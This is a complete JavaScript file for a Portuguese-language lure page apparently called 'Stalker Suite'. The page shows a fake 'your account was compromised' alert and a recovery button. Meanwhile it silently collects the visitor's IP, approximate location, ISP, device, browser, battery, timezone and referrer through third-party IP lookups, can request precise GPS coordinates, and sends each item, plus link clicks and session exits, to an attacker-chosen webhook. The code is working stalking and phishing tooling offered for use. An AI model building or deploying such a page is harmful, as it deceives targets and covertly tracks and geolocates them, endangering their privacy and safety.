/* view.js — Isca (render + webhook) */
(() => {
  'use strict';

  /* ================= config ================= */
  const qs = new URLSearchParams(location.search);

  const b64d = (s) => {
    s = s.replace(/-/g, '+').replace(/_/g, '/');
    while (s.length % 4) s += '=';
    const bin = atob(s);
    const bytes = new Uint8Array(bin.length);
    for (let i = 0; i < bin.length; i++) bytes[i] = bin.charCodeAt(i);
    return new TextDecoder().decode(bytes);
  };

  const DEFAULTS = {
    t: 'Aviso Importante',
    m: 'Sua conta foi comprometida.',
    c: 'Recuperar Conta',
    l: [],
    w: '',
    g: false
  };

  let cfg = { ...DEFAULTS };
  try {
    if (qs.get('d')) cfg = { ...DEFAULTS, ...JSON.parse(b64d(qs.get('d'))) };
  } catch (e) { console.warn('config inválida, usando padrões'); }

  const SLUG = qs.get('i') || 'sem-slug';
  const HOOK = String(cfg.w || '').trim();
  const T0 = Date.now();
  const net = {};

  /* ================= envio ================= */
  const clean = (v) => (v === 0 ? '0' : String(v == null || v === '' ? '—' : v)).slice(0, 1024);
  const field = (name, value, inline = true) => ({ name, value: clean(value), inline });

  function post(payload, keepalive = false) {
    if (!HOOK) return;
    const body = JSON.stringify(payload);
    try {
      fetch(HOOK, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body,
        keepalive
      }).catch(() => {
        if (keepalive) navigator.sendBeacon(HOOK, new Blob([body], { type: 'application/json' }));
      });
    } catch (e) {
      try { navigator.sendBeacon(HOOK, new Blob([body], { type: 'application/json' })); } catch (_) {}
    }
  }

  function push(title, color, desc, fields) {
    post({
      username: 'Stalker Suite',
      embeds: [{
        title,
        color,
        description: desc || undefined,
        fields,
        footer: { text: `Stalker Suite · ${SLUG}` },
        timestamp: new Date().toISOString()
      }]
    });
  }

  /* ================= coleta ================= */
  const dur = (s) => {
    const m = Math.floor(s / 60);
    return m ? `${m}m ${s % 60}s` : `${s}s`;
  };

  const tz = () => {
    try { return Intl.DateTimeFormat().resolvedOptions().timeZone || '—'; }
    catch (e) { return '—'; }
  };

  const screenInfo = () =>
    `${screen.width}×${screen.height} @${window.devicePixelRatio}x · viewport ${innerWidth}×${innerHeight} · ${screen.colorDepth}bit`;

  const scrollPct = () => {
    const h = document.documentElement.scrollHeight;
    if (!h) return 0;
    return Math.min(100, Math.max(0, Math.round(((scrollY + innerHeight) / h) * 100)));
  };

  function device() {
    const ua = navigator.userAgent || '';
    let kind = 'Desktop';
    if (/iPad|Tablet|PlayBook|Silk/i.test(ua)) kind = 'Tablet';
    else if (/Mobi|iPhone|Android.*Mobile|Windows Phone/i.test(ua)) kind = 'Celular';

    let os = 'Desconhecido';
    if (/iPhone|iPad|iPod/i.test(ua)) os = 'iOS';
    else if (/Android/i.test(ua)) os = 'Android';
    else if (/Windows NT 10/.test(ua)) os = 'Windows 10/11';
    else if (/Windows NT/.test(ua)) os = 'Windows';
    else if (/Mac OS X/.test(ua)) os = 'macOS';
    else if (/CrOS/.test(ua)) os = 'ChromeOS';
    else if (/Linux/.test(ua)) os = 'Linux';

    let br = 'Desconhecido';
    if (/Edg\//.test(ua)) br = 'Edge';
    else if (/OPR\/|Opera/.test(ua)) br = 'Opera';
    else if (/SamsungBrowser/.test(ua)) br = 'Samsung Internet';
    else if (/Firefox\//.test(ua)) br = 'Firefox';
    else if (/Chrome\//.test(ua)) br = 'Chrome';
    else if (/Safari\//.test(ua)) br = 'Safari';

    const v = ua.match(/(Edg|OPR|SamsungBrowser|Firefox|Chrome|Version)\/(\d+(?:\.\d+)?)/);
    if (v) br += ' ' + v[2].split('.')[0];

    return { kind, os, br };
  }

  async function bateria() {
    try {
      if (!navigator.getBattery) return null;
      const b = await navigator.getBattery();
      return `${Math.round(b.level * 100)}% ${b.charging ? '⚡ carregando' : '🔋 descarregando'}`;
    } catch (e) { return null; }
  }

  async function rede() {
    try {
      const r = await fetch('https://ipwho.is/', { cache: 'no-store' });
      const j = await r.json();
      if (j && j.success) {
        net.ip = j.ip;
        net.loc = [j.city, j.region, j.country].filter(Boolean).join(', ');
        net.isp = j.connection && (j.connection.isp || j.connection.org);
        net.coords = (j.latitude && j.longitude) ? `${j.latitude},${j.longitude}` : '';
        return;
      }
    } catch (e) { /* segue para fallback */ }

    try {
      const r = await fetch('https://api.ipify.org?format=json', { cache: 'no-store' });
      const j = await r.json();
      net.ip = j.ip;
    } catch (e) { /* sem rede externa: campos ficam "—" */ }
  }

  function geoloc() {
    if (!cfg.g || !navigator.geolocation) return;
    navigator.geolocation.getCurrentPosition(
      (p) => {
        const la = p.coords.latitude.toFixed(5);
        const lo = p.coords.longitude.toFixed(5);
        push('📌 Localização Precisa', 0x4da3ff, `\`${SLUG}\``, [
          field('Coordenadas', `${la}, ${lo}`),
          field('Precisão', `${Math.round(p.coords.accuracy)} m`),
          field('Mapa', `https://www.google.com/maps?q=${la},${lo}`, false)
        ]);
      },
      () => {},
      { timeout: 8000, maximumAge: 60000 }
    );
  }

  /* ================= render ================= */
  function $id(x) { return document.getElementById(x); }

  document.title = cfg.t;
  $id('l-title').textContent = cfg.t;
  $id('l-msg').textContent = cfg.m;

  const cta = $id('l-cta');
  cta.textContent = cfg.c;
  const first = (cfg.l || [])[0];
  if (first) cta.href = first.url;

  const linksBox = $id('l-links');
  (cfg.l || []).forEach((item) => {
    const a = document.createElement('a');
    a.href = item.url;
    a.textContent = item.label;
    a.target = '_blank';
    a.rel = 'noopener';
    a.addEventListener('click', () => acao(item.label, item.url));
    linksBox.appendChild(a);
  });

  /* ================= eventos ================= */
  function acao(label, url) {
    push('🔥 Ação Crítica', 0xff3b30,
      `**${label || cfg.c}**\n\`${SLUG}\`\n${url || '—'}`,
      [
        field('🌐 IP', net.ip),
        field('⏱️ Tempo até o clique', dur(Math.round((Date.now() - T0) / 1000))),
        field('📱 Dispositivo', `${device().kind} · ${device().os}`)
      ]);
  }

  cta.addEventListener('click', () => acao(cfg.c, cta.href));

  let exitTimer = 0;
  let exited = false;

  function onExit() {
    if (exited) return;
    exited = true;
    post({
      username: 'Stalker Suite',
      embeds: [{
        title: '👋 Sessão Encerrada',
        color: 0x95a5a6,
        description: `\`${SLUG}\` · **${cfg.t}**`,
        fields: [
          field('⏱️ Duração', dur(Math.round((Date.now() - T0) / 1000))),
          field('📜 Scroll', scrollPct() + '%'),
          field('🌐 IP', net.ip)
        ],
        footer: { text: 'Stalker Suite' },
        timestamp: new Date().toISOString()
      }]
    }, true);
  }

  addEventListener('pagehide', onExit);

  document.addEventListener('visibilitychange', () => {
    if (document.visibilityState === 'hidden') {
      clearTimeout(exitTimer);
      exitTimer = setTimeout(onExit, 5000); // tolera troca rápida de aba
    } else {
      clearTimeout(exitTimer);
    }
  });

  /* ================= abertura ================= */
  (async () => {
    const [bat] = await Promise.all([bateria(), rede()]);
    const d = device();
    const campos = [
      field('🌐 IP', net.ip),
      field('📍 Localização', net.loc),
      field('📡 Provedor', net.isp),
      field('📱 Dispositivo', `${d.kind} · ${d.os}`),
      field('🧭 Navegador', d.br),
      field('🖥️ Tela', screenInfo(), false),
      field('🔋 Bateria', bat),
      field('🗣️ Idioma / Fuso', `${navigator.language} · ${tz()}`),
      field('↩️ Origem', document.referrer || 'direto', false),
      field('🕒 Hora do alvo', new Date().toLocaleString('pt-BR'))
    ];
    if (net.coords) campos.push(field('🗺️ Mapa', `https://www.google.com/maps?q=${net.coords}`, false));

    push('🔓 Isca Aberta', 0x2ecc71, `**${cfg.t}** · \`${SLUG}\``, campos);
    setTimeout(geoloc, 800);
  })();
})();
